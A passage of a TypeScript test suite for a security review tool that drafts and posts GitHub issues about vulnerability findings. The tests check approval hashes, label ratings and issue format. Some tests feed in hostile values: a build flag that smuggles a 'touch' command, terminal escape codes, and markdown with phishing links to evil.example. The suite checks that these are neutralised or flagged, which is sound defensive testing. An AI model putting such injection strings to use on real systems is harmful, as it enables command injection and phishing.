    expect(reproduceCommand({ package: "alpha", test_target: "lib", test_filter: "test(poc_issue_1)", cargo_flags: " --release  --features a,b;touch x " })).toBe(
      "cargo nextest run --release --features 'a,b;touch' x -p alpha --lib -E 'test(poc_issue_1)' --no-fail-fast --no-tests=fail --no-capture",
    );
  });
});

describe("posting", () => {
  async function drafted(findings: TriageFinding[], served: ServedFinding[], state = fake()) {
    const value = tracked(batch(findings));
    const { deps } = harness(served, state);
    const report = await draftIssues(value.triagePath, deps);
    return { ...value, deps, state, report };
  }

  test("a draft that went stale after it was rendered is refused and nothing is posted", async () => {
    const served: ServedFinding[] = [{ key: "scan-7", status: "confirmed", kind: "scan_finding" }];
    const refused = async (value: Awaited<ReturnType<typeof drafted>>, sha: string, reason: string) => {
      await expect(postDrafts(value.triagePath, [{ finding_key: "scan-7", sha256: sha }], value.deps)).rejects.toThrow(reason);
      expect(posts(value.state)).toEqual([]);
    };
    const edit = (triagePath: string, change: (finding: TriageFinding) => void) => {
      const triage = readTriage(triagePath);
      change(triage.findings[0]);
      writeTriage(triagePath, triage);
    };

    const dropped = await drafted([scanFinding()], served);
    edit(dropped.triagePath, (finding) => Object.assign(finding, { overlaps: [{ issue: 9, decision: "drop" }] }));
    await refused(dropped, draftOf(dropped.report, "scan-7").sha256!, "scan-7: the finding gets no draft now");

    const relabelled = await drafted([scanFinding()], served);
    edit(relabelled.triagePath, (finding) => Object.assign(finding, { issue_labels: ["state:new", "stage:draft", "impact:low", "likelihood:low"] }));
    await refused(relabelled, draftOf(relabelled.report, "scan-7").sha256!, "scan-7: the draft has the labels state:new, stage:draft, impact:high, likelihood:med, the triage file has state:new, stage:draft, impact:low, likelihood:low");

    const state = fake();
    state.issues.push({ number: 12, title: "Earlier report", body: "## Assets\n\nalpha/src/lib.rs\n", labels: [] });
    const overlapped = await drafted([scanFinding()], served, state);
    expect(overlapped.report.drafts).toEqual([]);
    const manifestPath = join(overlapped.workDir, "drafts", "scan-7", "draft.json");
    writeFileSync(manifestPath, JSON.stringify({ ...JSON.parse(readFileSync(manifestPath, "utf-8")), problems: [] }));
    await refused(overlapped, listDrafts(overlapped.triagePath)[0].sha256, 'issue #12 "Earlier report" overlaps it on src/lib.rs');
  });

  test("a triage change to a finding in a sent request refuses a redraft and a post, even after a draft was edited", async () => {
    const changes: Partial<TriageFinding>[] = [{ impact: "medium", severity: "medium" }, { severity: "critical" }, { requirements: ["A non-default flag"] }, { selected: false }];
    for (const change of changes) {
      const { triagePath, deps, state, report } = await drafted([rated({})], [{ key: "issue-1", status: "confirmed", kind: "issue" }]);
      const file = draftOf(report, "issue-1").files[0];
      writeFileSync(file, `${readFileSync(file, "utf-8")}\nEdited by the researcher.\n`);
      const triage = JSON.parse(readFileSync(triagePath, "utf-8"));
      Object.assign(triage.findings[0], change);
      writeFileSync(triagePath, JSON.stringify(triage));
      const conflict = "issue-1: the request of alpha is in PoC job poc_1 and cannot change";
      await expect(draftIssues(triagePath, deps)).rejects.toThrow(conflict);
      await expect(postDrafts(triagePath, [{ finding_key: "issue-1", sha256: listDrafts(triagePath)[0].sha256 }], deps)).rejects.toThrow(conflict);
      expect(posts(state)).toEqual([]);
    }
  });

  test("a new issue posts with labels and rating paragraphs that match the triage rating, whatever the draft says", async () => {
    const served: ServedFinding[] = [{ key: "scan-7", status: "confirmed", kind: "scan_finding" }];
    const { triagePath, workDir, deps, state } = await drafted([scanFinding()], served);
    const low = ["state:new", "stage:draft", "impact:low", "likelihood:low"];
    const triage = readTriage(triagePath);
    triage.findings[0].issue_labels = low;
    writeTriage(triagePath, triage);
    const directory = join(workDir, "drafts", "scan-7");
    const manifest = JSON.parse(readFileSync(join(directory, "draft.json"), "utf-8"));
    writeFileSync(join(directory, "draft.json"), JSON.stringify({ ...manifest, labels: low, rating: { impact: "low", likelihood: "low" } }));
    const body = readFileSync(join(directory, "issue.md"), "utf-8");
    writeFileSync(join(directory, "issue.md"), body.replace(/a high impact/gi, "a low impact").replace(/a medium likelihood/gi, "a low likelihood"));
    const sha256 = listDrafts(triagePath)[0].sha256;
    let message = "";
    try {
      await postDrafts(triagePath, [{ finding_key: "scan-7", sha256 }], deps);
    } catch (error) {
      message = (error as Error).message;
    }
    expect(message).toContain("scan-7: the label impact:low disagrees with the impact rating high");
    expect(message).toContain("scan-7: the second-to-last paragraph of ## Description does not state high impact");
    expect(posts(state)).toEqual([]);
  });

  test("a new issue carries both axis labels of its rating, matched in any case, or informational only for an informational rating", async () => {
    const rating = { impact: "high", likelihood: "medium", severity: "high" };
    expect(labelProblems(["Impact:High", "LIKELIHOOD:Med"], null, rating)).toEqual([]);
    expect(labelProblems(["impact:high"], null, rating)).toEqual(["the issue has no likelihood label, its likelihood rating is medium"]);
    expect(labelProblems(["impact:high", "impact:low", "likelihood:med"], null, rating)).toEqual(["the issue has more than one impact label: impact:high, impact:low"]);
    expect(labelProblems(["informational"], null, rating)).toEqual([
      "the informational label needs a rating informational on all three axes, the triage file rates impact high and likelihood medium",
      "the issue has no impact label, its impact rating is high",
      "the issue has no likelihood label, its likelihood rating is medium",
    ]);
    const informational = { impact: "informational", likelihood: "informational", severity: "informational" };
    expect(labelProblems(["Informational"], null, informational)).toEqual([]);
    expect(labelProblems(["state:new"], null, informational)).toEqual(["the rating is informational on all three axes, the issue needs the informational label"]);
    const served: ServedFinding[] = [{ key: "scan-7", status: "confirmed", kind: "scan_finding" }];
    const unlabelled = await drafted([scanFinding({ issue_labels: ["state:new", "stage:draft"] })], served);
    expect(unlabelled.report.drafts).toEqual([]);
    expect(JSON.stringify(unlabelled.report.problems)).toContain("the issue has no impact label, its impact rating is high");
  });

  test("a finding a PoC job returns outside the request stored for it gets no draft", async () => {
    const { report } = await drafted(
      [rated({}), scanFinding({ selected: false })],
      [
        { key: "issue-1", status: "confirmed", kind: "issue" },
        { key: "scan-7", status: "confirmed", kind: "scan_finding" },
      ],
    );
    expect(report.drafts.map((draft) => draft.finding_key)).toEqual(["issue-1"]);
    expect(report.results.find((result) => result.finding_key === "scan-7")!.reason).toBe(
      "PoC job poc_1 returned this finding, but the request the triage file stored for it does not hold it, so it gets no draft",
    );
  });

  test("a job entry without its request is refused", () => {
    const value = tracked(batch([rated({})]));
    const triage = JSON.parse(readFileSync(value.triagePath, "utf-8"));
    delete triage.jobs[0].request;
    writeFileSync(value.triagePath, JSON.stringify(triage));
    expect(() => readTriage(value.triagePath)).toThrow("jobs[0] has no request");
  });

  test("the post dialog shows no control characters from a draft", async () => {
    const { triagePath, report } = await drafted([scanFinding()], [{ key: "scan-7", status: "confirmed", kind: "scan_finding" }]);
    const draft = draftOf(report, "scan-7");
    const manifestPath = join(draft.directory, "draft.json");
    const manifest = JSON.parse(readFileSync(manifestPath, "utf-8"));
    writeFileSync(manifestPath, JSON.stringify({ ...manifest, title: `${manifest.title}\u001b[2J`, labels: [...manifest.labels, "\u001b]8;;x\u0007y"] }));
    const question = approvalQuestion(triagePath, [{ finding_key: "scan-7", sha256: listDrafts(triagePath)[0].sha256 }]);
    expect(question).not.toMatch(/[\u0000-\u0008\u000b-\u001f\u007f-\u009f]/);
  });

  test("refuses a draft whose sha256 differs from the approved value and sends nothing", async () => {
    const { triagePath, deps, state, report } = await drafted([rated({})], [{ key: "issue-1", status: "confirmed", kind: "issue" }]);
    const draft = draftOf(report, "issue-1");
    writeFileSync(draft.files[0], readFileSync(draft.files[0], "utf-8").replace("Confirmed on", "Shown on"));
    await expect(postDrafts(triagePath, [{ finding_key: "issue-1", sha256: draft.sha256! }], deps)).rejects.toThrow("the approved value is");
    await expect(postDrafts(triagePath, [{ finding_key: "issue-1", sha256: "f".repeat(64) }], deps)).rejects.toThrow("nothing was posted");
    expect(posts(state)).toEqual([]);
  });

  test("an edited new issue is checked again before posting", async () => {
    const { triagePath, deps, state, report } = await drafted([scanFinding()], [{ key: "scan-7", status: "confirmed", kind: "scan_finding" }]);
    const draft = draftOf(report, "scan-7");
    writeFileSync(draft.files[0], readFileSync(draft.files[0], "utf-8").replace("## Recommendation", "See src/lib.rs:3 for details.\n\n## Recommendation"));
    const current = listDrafts(triagePath)[0].sha256;
    await expect(postDrafts(triagePath, [{ finding_key: "scan-7", sha256: current }], deps)).rejects.toThrow("the line reference src/lib.rs:3");
    expect(posts(state)).toEqual([]);
  });

  test("a new issue is created with its labels, then its first comment, and a second run sends nothing", async () => {
    const { triagePath, workDir, deps, state, report } = await drafted([scanFinding()], [{ key: "scan-7", status: "confirmed", kind: "scan_finding" }]);
    const draft = draftOf(report, "scan-7");
    const result = await postDrafts(triagePath, [{ finding_key: "scan-7", sha256: draft.sha256! }], deps);
    expect(posts(state).map((request) => request.path)).toEqual([`/repos/${REVIEW}/issues`, `/repos/${REVIEW}/issues/101/comments`]);
    expect(posts(state)[0].body).toEqual({ title: draft.title, body: readFileSync(draft.files[0], "utf-8"), labels: draft.labels });
    expect(result.outcomes[0]).toMatchObject({ status: "posted", issue: 101, sent: 2 });
    const record = readPosted(workDir).posts[0];
    expect(record).toMatchObject({ finding_key: "scan-7", issue: 101, created_issue: true, complete: true, sha256: draft.sha256 });
    expect(draftOf(await draftIssues(triagePath, deps), "scan-7").status).toBe("posted");
    await postDrafts(triagePath, [{ finding_key: "scan-7", sha256: draft.sha256! }], deps);
    expect(posts(state)).toHaveLength(2);
  });

  test("after the issue is created and its first comment fails, a second run posts only the comment", async () => {
    const state = fake();
    state.failComment = () => true;
    const { triagePath, workDir, deps, report } = await drafted([scanFinding()], [{ key: "scan-7", status: "confirmed", kind: "scan_finding" }], state);
    const draft = draftOf(report, "scan-7");
    await expect(postDrafts(triagePath, [{ finding_key: "scan-7", sha256: draft.sha256! }], deps)).rejects.toThrow("GitHub answered 500");
    expect(readPosted(workDir).posts[0]).toMatchObject({ issue: 101, complete: false, parts: [] });
    state.failComment = null;
    await postDrafts(triagePath, [{ finding_key: "scan-7", sha256: draft.sha256! }], deps);
    expect(posts(state).map((request) => request.path)).toEqual([`/repos/${REVIEW}/issues`, `/repos/${REVIEW}/issues/101/comments`, `/repos/${REVIEW}/issues/101/comments`]);
    expect(state.issues.filter((issue) => issue.title === draft.title)).toHaveLength(1);
  });

  test("after an issue was created, an edited draft for the same finding is refused and no second issue is filed", async () => {
    const state = fake();
    state.failComment = () => true;
    const { triagePath, deps, report } = await drafted([scanFinding()], [{ key: "scan-7", status: "confirmed", kind: "scan_finding" }], state);
    const draft = draftOf(report, "scan-7");
    await expect(postDrafts(triagePath, [{ finding_key: "scan-7", sha256: draft.sha256! }], deps)).rejects.toThrow("GitHub answered 500");
    writeFileSync(draft.files[0], readFileSync(draft.files[0], "utf-8").replace("Check that the input", "Verify that the input"));
    state.failComment = null;
    const edited = listDrafts(triagePath)[0].sha256;
    await expect(postDrafts(triagePath, [{ finding_key: "scan-7", sha256: edited }], deps)).rejects.toThrow("issue #101 was created for this finding from an earlier version");
    expect(posts(state)).toHaveLength(2);
    expect(state.issues.filter((issue) => issue.title === draft.title)).toHaveLength(1);
  });

  test("a lost issues-posted.json still finds the created issue by its title and body", async () => {
    const state = fake();
    state.failComment = () => true;
    const { triagePath, workDir, deps, report } = await drafted([scanFinding()], [{ key: "scan-7", status: "confirmed", kind: "scan_finding" }], state);
    const draft = draftOf(report, "scan-7");
    await expect(postDrafts(triagePath, [{ finding_key: "scan-7", sha256: draft.sha256! }], deps)).rejects.toThrow();
    rmSync(join(workDir, "issues-posted.json"));
    state.failComment = null;
    const result = await postDrafts(triagePath, [{ finding_key: "scan-7", sha256: draft.sha256! }], deps);
    expect(result.outcomes[0].issue).toBe(101);
    expect(state.issues.filter((issue) => issue.title === draft.title)).toHaveLength(1);
  });

  test("when the second part of a split fails, a second run posts only that part", async () => {
    const large = (lines: number) => `diff --git a/x b/x\n${Array.from({ length: lines }, (_, index) => `+// line ${index} ${"y".repeat(60)}`).join("\n")}\n`;
    const state = fake();
    state.failComment = (_, body) => body.startsWith("`fix.patch`");
    const { triagePath, deps, report } = await drafted([rated({})], [{ key: "issue-1", status: "confirmed", kind: "issue", testPatch: large(400), fixPatch: large(500) }], state);
    const draft = draftOf(report, "issue-1");
    await expect(postDrafts(triagePath, [{ finding_key: "issue-1", sha256: draft.sha256! }], deps)).rejects.toThrow("GitHub answered 500");
    expect(state.comments.get(1)).toHaveLength(1);
    expect(draftOf(await draftIssues(triagePath, deps), "issue-1").status).toBe("ready");
    state.failComment = null;
    await postDrafts(triagePath, [{ finding_key: "issue-1", sha256: draft.sha256! }], deps);
    expect(state.comments.get(1)!.map((body) => body.slice(0, 20))).toEqual([readFileSync(draft.files[0], "utf-8").slice(0, 20), "`fix.patch` for the "]);
  });

  test("labels GitHub dropped from a new issue fail loudly", async () => {
    const state = fake();
    state.dropLabels = true;
    const { triagePath, workDir, deps, report } = await drafted([scanFinding()], [{ key: "scan-7", status: "confirmed", kind: "scan_finding" }], state);
    await expect(postDrafts(triagePath, [{ finding_key: "scan-7", sha256: draftOf(report, "scan-7").sha256! }], deps)).rejects.toThrow("without the labels state:new, stage:draft, impact:high, likelihood:med");
    expect(readPosted(workDir).posts[0]).toMatchObject({ issue: 101, complete: false });
  });

  test("posting without the review token sends nothing", async () => {
    const { triagePath, deps, state, report } = await drafted([rated({})], [{ key: "issue-1", status: "confirmed", kind: "issue" }]);
    delete process.env.SECSTANT_REVIEW_GITHUB_TOKEN;
    setGhRunner(async () => ({ kind: "not_logged_in" }));
    try {
      await expect(postDrafts(triagePath, [{ finding_key: "issue-1", sha256: draftOf(report, "issue-1").sha256! }], deps)).rejects.toThrow("SECSTANT_REVIEW_GITHUB_TOKEN");
    } finally {
      process.env.SECSTANT_REVIEW_GITHUB_TOKEN = REVIEW_TOKEN;
      setGhRunner(null);
    }
    expect(posts(state)).toEqual([]);
  });
});

describe("format checks", () => {
  const context = () => ({ checkout: readCheckout(fixture.top), codebases: batchCodebases() });
  function batchCodebases() {
    return [{ key: "alpha", path: "code/alpha", repository: "example/alpha", clone_url: "https://github.com/example/alpha", commit_sha: fixture.commits.alpha, worktree_commit_sha: null, confirmed_by_user: true }];
  }
  const good = [
    "<!-- version: v9.9.9 -->",
    "",
    "## Assets",
    "",
    "alpha/src/lib.rs",
    "",
    "## Description",
    "",
    "The length is trusted.",
    "",
    '```rust title="alpha/src/lib.rs::parse()"',
    ALPHA_LIB.split("\n")[1],
    "```",
    "",
    "This issue has a high impact. It panics.",
    "",
    "This issue has a low likelihood. It needs a peer.",
    "",
    "## Recommendation",
    "",
    "Check the length.",
    "",
  ].join("\n");
  const rating = { impact: "high", likelihood: "low" };

  test("a body that follows the rules has no problem", () => {
    expect(newIssueProblems(good, ["impact:high", "likelihood:low"], rating, context())).toEqual([]);
  });

  test("each broken rule is reported", () => {
    const cases: [string, string][] = [
      [good.replace("## Assets", "Intro text.\n\n## Assets"), "text before the first heading"],
      [good.replace("## Recommendation", "### Notes\n\n## Recommendation"), 'the heading "### Notes"'],
      [good.replace("The length is trusted.", "See lib.rs:12."), "the line reference lib.rs:12"],
      [good.replace("The length is trusted.", "As pocs/12-x shows."), "pocs/12-x refers to the review's own material"],
      [good.replace("The length is trusted.", "Scan finding F-009 shows it."), "F-009 is an internal id"],
      [good.replace('```rust title="alpha/src/lib.rs::parse()"', "```diff"), "a diff fence"],
      [good.replace(ALPHA_LIB.split("\n")[1], "    let length = 0;"), 'the fenced line "let length = 0;" is not in alpha/src/lib.rs'],
      [good.replace("alpha/src/lib.rs\n\n## Description", "alpha/src/util.rs\n\n## Description"), "which ## Assets does not list"],
      [good.replace("This issue has a high impact. It panics.", "It panics."), "does not state high impact"],
      [good.replace("This issue has a low likelihood. It needs a peer.", "It needs a peer."), "does not state low likelihood"],
      [good.replace("Check the length.", "TBD"), "## Recommendation is a placeholder"],
    ];
    for (const [body, expected] of cases) {
      expect(newIssueProblems(body, ["impact:high", "likelihood:low"], rating, context()).join("\n")).toContain(expected);
    }
  });

  test("only a rating informational on all three axes needs no rating paragraphs", () => {
    const body = good.replace("This issue has a high impact. It panics.\n\nThis issue has a low likelihood. It needs a peer.\n\n", "");
    const informational = { impact: "informational", likelihood: "informational", severity: "informational" };
    expect(newIssueProblems(body, ["informational"], informational, context())).toEqual([]);
    expect(newIssueProblems(body, ["informational"], rating, context())).toContain("## Description needs an impact paragraph and a likelihood paragraph at its end");
  });

  test("a misc issue may leave out the rating paragraphs, but any level it states is the rating's own", () => {
    const bare = good.replace("This issue has a high impact. It panics.\n\nThis issue has a low likelihood. It needs a peer.\n\n", "");
    expect(newIssueProblems(bare, ["misc", "impact:high", "likelihood:low"], rating, context())).toEqual([]);
    expect(newIssueProblems(good, ["misc", "impact:high", "likelihood:low"], rating, context())).toEqual([]);
    const lowered = good.replace("a high impact", "a low impact").replace("a low likelihood", "a High likelihood");
    expect(newIssueProblems(lowered, ["Misc", "impact:high", "likelihood:low"], rating, context())).toEqual([
      "## Description states low impact, the rating is high impact",
      "## Description states high likelihood, the rating is low likelihood",
    ]);
    const restated = good.replace("The length is trusted.", "The length is trusted. The impact is medium.");
    expect(newIssueProblems(restated, ["misc", "impact:high", "likelihood:low"], rating, context())).toEqual(["## Description states medium impact, the rating is high impact"]);
  });

  test("a template with another heading is refused, and its comments are kept", () => {
    expect(() => parseTemplate("x.md", "## Assets\n\n## Impact\n")).toThrow('"## Impact"');
    const template = parseTemplate("t.md", TEMPLATE);
    expect(template.preamble).toEqual(["<!-- version: v9.9.9 -->"]);
    expect(template.sections.map((section) => [section.heading, section.comments.length])).toEqual([["Assets", 0], ["Description", 0], ["Recommendation", 5]]);
  });
});

const LINT_SCRIPT = process.env.SECSTANT_TEST_ISSUE_LINT?.trim() || "";

describe("issue lint", () => {
  test.skipIf(LINT_SCRIPT === "")(
    `each new-issue body passes the review repository's lint script${LINT_SCRIPT ? "" : " (skipped: set SECSTANT_TEST_ISSUE_LINT to the lint script in a throwaway clone of the review repository)"}`,
    async () => {
      expect(existsSync(LINT_SCRIPT)).toBe(true);
      const cases: TriageFinding[] = [
        scanFinding(),
        scanFinding({ impact: "low", likelihood: "low", severity: "low", issue_labels: ["state:new", "stage:draft", "impact:low", "likelihood:low"] }),
        scanFinding({ impact: "informational", likelihood: "informational", severity: "informational", issue_labels: ["state:new", "stage:draft", "informational"] }),
      ];
      const scratch = mkdtempSync(join(tmpdir(), "secstant-lint-"));
      cleanup.push(scratch);
      for (const [index, finding] of cases.entries()) {
        const { triagePath } = tracked(batch([finding]));
        const report = await draftIssues(triagePath, harness([{ key: "scan-7", status: "confirmed", kind: "scan_finding" }]).deps);
        const draft = draftOf(report, "scan-7");
        const body = readFileSync(draft.files[0], "utf-8");
        const file = join(scratch, `issue-${index}.md`);
        mkdirSync(scratch, { recursive: true });
        writeFileSync(file, `---\nlabels:\n${draft.labels!.map((label) => `  - ${label}\n`).join("")}---\n${body}`);
        const lint = spawnSync("python3", ["-I", LINT_SCRIPT, file, "--src", join(fixture.top, "code")], { encoding: "utf-8" });
        expect(`${lint.stdout}${lint.stderr}`.trim()).toBe("0 problem(s)");
        expect(lint.status).toBe(0);
      }
    },
  );
});

describe("issue tools", () => {
  function storeSignIn(staff: boolean): void {
    mkdirSync(join(configHome, "secstant"), { recursive: true });
    const entry = { clientId: "client_1", apiUrl: "https://api.workos.example", organizationId: null, user: { id: "user_1" }, tokens: "file", accessToken: "a", refreshToken: "r", staff };
    writeFileSync(join(configHome, "secstant", "credentials.json"), JSON.stringify({ version: 2, service: SERVICE, servers: { [SERVICE]: entry } }));
  }

  async function connected(fetchFn: typeof fetch, service: ServiceClient, dialogs: boolean, answer: "accept" | "decline" = "accept", staff = true) {
    storeSignIn(staff);
    const session = new ServiceSession(new CommandInput([], { service: SERVICE }));
    const context = session.context();
    context.service = async () => service;
    session.context = () => context;
    const server = new McpServer({ name: "issue-tools-test", version: "1" });
    registerPocIssueTools(server, session, fetchFn);
    const client = new Client({ name: "issue-tools-test", version: "1" }, dialogs ? { capabilities: { elicitation: {} } } : {});
    const asked: string[] = [];
    if (dialogs) {
      client.setRequestHandler(ElicitRequestSchema, async (request) => {
        asked.push(String(request.params.message));
        return { action: answer };
      });
    }
    const [local, remote] = InMemoryTransport.createLinkedPair();
    await server.connect(remote);
    await client.connect(local);
    const call = async (name: string, args: Record<string, unknown>) => {
      const reply = CallToolResultSchema.parse(await client.callTool({ name, arguments: args }));
      const [item] = reply.content;
      if (item.type !== "text") throw new Error("Expected text result");
      return { isError: reply.isError === true, body: JSON.parse(item.text) as Record<string, any> };
    };
    return { call, client, asked, close: () => Promise.all([client.close(), server.close()]) };
  }

  test("drafts come back with their sha256, and a declined dialog posts nothing", async () => {
    const { triagePath } = tracked(batch([rated({}), scanFinding()]));
    const { deps, state } = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }, { key: "scan-7", status: "confirmed", kind: "scan_finding" }]);
    const service = await deps.service();
    const declined = await connected(deps.fetch, service, true, "decline");
    try {
      const drafted = await declined.call("secstant_poc_issue_drafts", { triage_path: triagePath });
      expect(drafted.isError).toBe(false);
      expect(drafted.body.drafts.map((draft: { finding_key: string; sha256: string }) => [draft.finding_key, /^[0-9a-f]{64}$/.test(draft.sha256)])).toEqual([["issue-1", true], ["scan-7", true]]);
      expect(drafted.body.next).toContain("secstant_poc_issues_post");
      const approved = drafted.body.drafts.map((draft: { finding_key: string; sha256: string }) => ({ finding_key: draft.finding_key, sha256: draft.sha256 }));
      const result = await declined.call("secstant_poc_issues_post", { triage_path: triagePath, approved });
      expect(result.body.posted).toBe(false);
      expect(declined.asked[0]).toContain("Comments on existing issues (1):");
      expect(declined.asked[0]).toContain("New issues (1):");
      expect(posts(state)).toEqual([]);
    } finally {
      await declined.close();
    }
    const accepted = await connected(deps.fetch, service, true, "accept");
    try {
      const drafted = await accepted.call("secstant_poc_issue_drafts", { triage_path: triagePath });
      const approved = drafted.body.drafts.map((draft: { finding_key: string; sha256: string }) => ({ finding_key: draft.finding_key, sha256: draft.sha256 }));
      const result = await accepted.call("secstant_poc_issues_post", { triage_path: triagePath, approved });
      expect(result.body.posted).toBe(true);
      expect(posts(state).map((request) => request.path)).toEqual([`/repos/${REVIEW}/issues/1/comments`, `/repos/${REVIEW}/issues`, `/repos/${REVIEW}/issues/101/comments`]);
    } finally {
      await accepted.close();
    }
  });

  test("the issue tools are absent for a non-staff sign-in", async () => {
    const { deps } = harness([]);
    const tools = await connected(deps.fetch, await deps.service(), false, "accept", false);
    try {
      expect((await tools.client.listTools()).tools.map((tool) => tool.name).filter((name) => name.includes("poc"))).toEqual([]);
    } finally {
      await tools.close();
    }
  });

  test("without dialogs the post returns the terminal command and posts nothing", async () => {
    const { triagePath } = tracked(batch([rated({})]));
    const { deps, state } = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }]);
    const tools = await connected(deps.fetch, await deps.service(), false);
    try {
      const drafted = await tools.call("secstant_poc_issue_drafts", { triage_path: triagePath });
      const sha256 = drafted.body.drafts[0].sha256;
      const result = await tools.call("secstant_poc_issues_post", { triage_path: triagePath, approved: [{ finding_key: "issue-1", sha256 }] });
      expect(result.isError).toBe(false);
      expect(result.body.posted).toBe(false);
      expect(result.body.command).toBe(`secstant poc issues post --triage ${triagePath}`);
      expect(result.body.next).toContain("Do not run it for them");
      expect(posts(state)).toEqual([]);
      const relative = await tools.call("secstant_poc_issue_drafts", { triage_path: "triage.json" });
      expect(relative.body.code).toBe("invalid_argument");
    } finally {
      await tools.close();
    }
  });

  test("the draft and post tools refuse a triage file tracked by git", async () => {
    const { triagePath } = tracked(batch([rated({})]));
    const { deps, state } = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }]);
    const tools = await connected(deps.fetch, await deps.service(), true);
    const repo = mkdtempSync(join(tmpdir(), "poc-tracked-"));
    try {
      writeFileSync(join(repo, "Triage.json"), readFileSync(triagePath));
      const git = (args: string[]) => spawnSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@example.com", ...args], { encoding: "utf-8" });
      expect(git(["init", "-q"]).status).toBe(0);
      expect(git(["add", "Triage.json"]).status).toBe(0);
      expect(git(["commit", "-q", "-m", "batch"]).status).toBe(0);
      const path = join(repo, "triage.json");
      expect((await tools.call("secstant_poc_issue_drafts", { triage_path: path })).body.code).toBe("triage_tracked");
      expect((await tools.call("secstant_poc_issues_post", { triage_path: path, approved: [{ finding_key: "issue-1", sha256: "e".repeat(64) }] })).body.code).toBe("triage_tracked");
      expect(posts(state)).toEqual([]);
    } finally {
      rmSync(repo, { recursive: true, force: true });
      await tools.close();
    }
  });

  test("with dialogs a changed sha256 is refused and nothing is posted", async () => {
    const { triagePath } = tracked(batch([rated({})]));
    const { deps, state } = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }]);
    const tools = await connected(deps.fetch, await deps.service(), true);
    try {
      await tools.call("secstant_poc_issue_drafts", { triage_path: triagePath });
      const result = await tools.call("secstant_poc_issues_post", { triage_path: triagePath, approved: [{ finding_key: "issue-1", sha256: "e".repeat(64) }] });
      expect(result.isError).toBe(true);
      expect(result.body.code).toBe("draft_not_approved");
      expect(posts(state)).toEqual([]);
    } finally {
      await tools.close();
    }
  });
});

describe("issue commands", () => {
  async function command(path: string, values: Record<string, string | boolean | string[]>) {
    const input = new CommandInput([], { json: true, ...values });
    const context = new ServiceContext(input);
    spyOn(context, "info").mockImplementation(() => {});
    const printed: unknown[] = [];
    spyOn(context, "printJson").mockImplementation((value) => void printed.push(value));
    const spec = customerGroup.commands.find((entry) => entry.path.join(" ") === path)!;
    const code = await spec.run(context, input);
    return { code, printed: printed[0] as Record<string, any> };
  }

  test("draft, then post refuses without approval, takes --approve at the shown sha256, and --yes approves every draft", async () => {
    const { triagePath } = tracked(batch([rated({}), scanFinding()]));
    const { deps, state } = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }, { key: "scan-7", status: "confirmed", kind: "scan_finding" }]);
    const network = spyOn(globalThis, "fetch").mockImplementation(Object.assign(deps.fetch, { preconnect: fetch.preconnect }));
    const service = spyOn(ServiceContext.prototype, "service").mockResolvedValue(await deps.service());
    try {
      const drafted = await command("poc issues draft", { triage: triagePath });
      expect(drafted.code).toBe(0);
      const sums = Object.fromEntries(drafted.printed.drafts.map((draft: { finding_key: string; sha256: string }) => [draft.finding_key, draft.sha256]));
      await expect(command("poc issues post", { triage: triagePath })).rejects.toThrow("pass --yes or --approve");
      await expect(command("poc issues post", { triage: triagePath, approve: ["issue-1=abc"] })).rejects.toThrow("--approve takes");
      const one = await command("poc issues post", { triage: triagePath, approve: [`issue-1=${sums["issue-1"]}`] });
      expect(one.printed.outcomes.map((outcome: { finding_key: string }) => outcome.finding_key)).toEqual(["issue-1"]);
      expect(posts(state)).toHaveLength(1);
      const all = await command("poc issues post", { triage: triagePath, yes: true });
      expect(all.printed.outcomes.map((outcome: { finding_key: string; status: string }) => [outcome.finding_key, outcome.status])).toEqual([["issue-1", "posted"], ["scan-7", "posted"]]);
      expect(posts(state)).toHaveLength(3);
    } finally {
      service.mockRestore();
      network.mockRestore();
    }
  });
});

test("the network guard throws on every GitHub host", async () => {
  for (const url of ["https://api.github.com/repos/a/b/issues", "https://github.com/a/b/info/refs", "https://uploads.github.com/x", "https://raw.githubusercontent.com/a/b/c"]) {
    await expect(globalThis.fetch(url, { method: "POST" })).rejects.toThrow("real GitHub host");
  }
});

describe("service text and post confirmations", () => {
  async function drafted(findings: TriageFinding[], served: ServedFinding[], state = fake()) {
    const value = tracked(batch(findings));
    const { deps } = harness(served, state);
    const report = await draftIssues(value.triagePath, deps);
    return { ...value, deps, state, report };
  }

  function writeUp(trigger: string, repository = "example/alpha") {
    const marker = markerLine("issue-1", "a".repeat(64));
    const parts = {
      marker,
      repository,
      commit: "0".repeat(40),
      summary: null,
      rating: { impact: "high", likelihood: "medium", severity: "high" },
      labelRating: null,
      trigger,
      impact: null,
      requirements: ["Default configuration"],
      rootCause: [{ text: "The length is trusted.", file: "src/lib.rs", start_line: 3, end_line: 4 }],
      poc: { pinned_exit: 0, fixed_exit: 100, package: "p", test_target: "lib", test_filter: "frame", cargo_flags: "" },
      pocDescription: "The test sends a long frame.",
      fixDescription: "Check the length.",
      testPatch: "diff --git a/x b/x\n+```\n+</details>\n",
      fixPatch: "diff --git a/y b/y\n",
    } as unknown as Parameters<typeof renderWriteUp>[0];
    return { marker, full: renderWriteUp(parts).full };
  }

  test("the write-up template itself passes the comment checks", () => {
    const { marker, full } = writeUp("A peer sends a frame with `len = 2^32` and an `@audit` note.");
    expect(commentProblems([full], marker, ["example/alpha"])).toEqual([]);
  });

  test("mentions, links, images, raw HTML and headings in service text are draft problems", () => {
    const { marker, full } = writeUp(
      "A peer sends a frame.\n\n# Urgent\n@acme/security rotate keys at [portal](https://evil.example/login) ![x](https://evil.example/p.png)\n<!-- hidden when rendered -->\nSee https://evil.example/raw and <b>bold</b>.",
    );
    const problems = commentProblems([full], marker, ["example/alpha"]);
    const has = (text: string) => expect(problems.some((problem) => problem.includes(text))).toBe(true);
    has('the heading "# Urgent" is not a heading of the write-up');
    has("the mention @acme/security");
    has("a link to https://evil.example/login");
    has("an image ![x](");
    has("an HTML comment");
    has("a link to https://evil.example/raw");
    has("raw HTML");
  });

  test("a new issue line with an inline comment is checked like any other, and a tilde fence is a fence", () => {
    const context = { checkout: { top: "/nonexistent", repository: "o/r", ref: "main", commitSha: "0".repeat(40) }, codebases: [] } as unknown as Parameters<typeof newIssueProblems>[3];
    const body = (extra: string) =>
      ["## Assets", "", "alpha/src/lib.rs", "", "## Description", "", "Summary text.", extra, "", "This issue has a high impact. x", "", "This issue has a medium likelihood. y", "", "## Recommendation", "", "Check the length.", ""].join("\n");
    const rating = { impact: "high", likelihood: "medium" };
